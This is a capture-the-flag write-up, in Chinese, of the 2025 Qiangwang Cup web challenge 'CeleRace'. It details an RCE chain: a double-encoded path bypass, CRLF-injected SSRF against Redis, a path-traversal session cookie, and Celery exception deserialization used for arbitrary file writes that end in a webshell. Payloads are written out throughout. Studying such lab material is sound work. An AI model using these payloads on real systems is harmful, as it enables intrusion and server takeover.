---
赛事: 强网杯（第九届）
年份: 2025
阶段: 初赛
题目: CeleRace
方向: Web
来源: https://sakuraraindrop.github.io/2025/11/04/强网杯S9-web, http://gensokyo.cn/2025/10/19/celerace/, https://www.cnblogs.com/LAMENTXU/articles/19156437
抓取时间: 2026-12-13
完整度: 完整
---

# CeleRace / Web

## 题面
> Carefully Read...Celeritously Race...Get a CRITICAL RCE...!

## 分析

### 1. 架构
自研「MiniFlask」框架 + Celery + Redis：

```
src/app.py         路由
src/tasks.py       fetch_task（把请求原样拼进 socket）
src/auth.py        注册/登录
src/session.py     文件 session
src/crypto.py      密码哈希
src/storage.py     存储
framework/app.py   MiniFlask 本体（含 DiagnosticsPersistError）
framework/session.py
static/*           前端
docker/redis.acl   权限配置
```

### 2. 第一个洞：双重编码绕过中间件
```python
@app.post("/tasks/fetch/<path:target>", middlewares=[require_admin])
def fetch(target): ...
```
`require_admin` 检查 `session.get("role") != "admin"`；正常注册是 `role=user`。

但 `MiniFlask` 的路由匹配对 URL 的规范化不严，用**双重编码的 `..`** 就能绕过中间件：

```
POST /tasks/fetch/%252e%252e/%252e%252e/x
```

### 3. 第二个洞：`verb` 可控 → SSRF 打 Redis
`tasks.py`：
```python
def fetch_task(url, host_header, body, verb):
    ...
    req = f"{verb} {path} HTTP/1.1\r\nHost: {request_host}\r\n..."
    sock.send(req)
```
`verb` 是可控的（请求体 JSON 里的字段），直接拼进原始 HTTP 请求 → 可以做 **请求走私/CRLF 注入**：
```python
url  = "http://127.0.0.1:6379/"
verb = "info\r\nquit\r\n"
```
Redis 未授权（`redis.acl` = `user default on nopass ~* &* +@all -SAVE -SLAVEOF -MODULE -CONFIG -MONITOR -CLIENT`），所以能直接执行大部分命令。

### 4. 第三个洞：`DiagnosticsPersistError` 任意写文件
CVE-2021-23727（Celery 反序列化异常类）已被修（要求 `exc_type` 必须是 `Exception` 子类），但 `framework/app.py` 里留了一个**未被使用**的：

```python
class DiagnosticsPersistError(Exception):
    def __init__(self, payload):
        if os.path.exists("/tmp/debug"):
            self._maybe_persist(payload)

    def _maybe_persist(self, payload):
        info = self._decode_payload(payload)
        path = Path(info["path"])
        mode = info.get("mode", "w")
        content = info["content"]
        if info.get("encoding") == "base64":
            content = base64.b64decode(content)
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(content, encoding=info.get("encoding", "utf-8"))

    def _decode_payload(self, payload):
        try:
            return json.loads(payload)
        except Exception:
            return json.loads(bytes.fromhex(payload).decode())
```

利用：往 Redis 里塞一条「任务结果为 FAILURE」的记录，`exc_type` 设成这个类：

```json
{"status":"FAILURE","result":{
  "exc_type":"DiagnosticsPersistError",
  "exc_message":"{\"path\":\"/tmp/test\",\"content\":\"123\"}",
  "exc_module":"framework.app"}}
```
然后请求 `/tasks/result`，Celery 反序列化异常时会实例化该类 → **任意文件写**。

### 5. 前置：造 `/tmp/debug`
`framework/session.py`：
```python
class FileSessionManager:
    def _session_path(self, sid):
        return os.path.join(self.directory, f"{sid}")
    def _normalize_sid(self, sid):
        return sid.strip()[:256]        # 只 strip + 截断，不校验 ".."！
```
所以只要 Cookie 里放 `mini_session=../../tmp/debug`，写 session 时就会在 `/tmp/debug` 落一个文件 → 满足 `exists("/tmp/debug")`。

### 6. 串起来（完整 RCE 链）
1. 注册普通用户 → 拿到 `mini_session`；
2. 把 `mini_session` 改成 `../../tmp/debug`，随便访问一个会写 session 的路由 → `/tmp/debug` 出现；
3. 双重编码 `..` 绕过 `require_admin`，用 `POST /tasks/fetch/%252e%252e/%252e%252e/x` 打 Redis：
   - `SET` 一条 exc 记录；
4. `GET /tasks/result?id=...` 触发实例化 → `/var/www/.../public/1.php` 落地；
5. 访问 webshell。

### 7. 参考脚本
`redis_ssrf.py`：
```python
TARGET = "http://localhost:5001"
bypass_path = "/tasks/fetch/%252e%252e/%252e%252e/x"
# queue_fetch_via_bypass() + 轮询 /tasks/result?id=
```

## 脚本
`redis_ssrf.py`（SSRF + Redis 写入）、`gen_session.py`（造 /tmp/debug）。

## flag
公开题解未给出 flag 明文。

## 备注
- 这题的三个洞正好对应题面三个词：Carefully Read（读代码找 `DiagnosticsPersistError`）、Celeritously Race（Celery）、CRITICAL RCE。
- 参考：<http://gensokyo.cn/2025/10/19/celerace/>
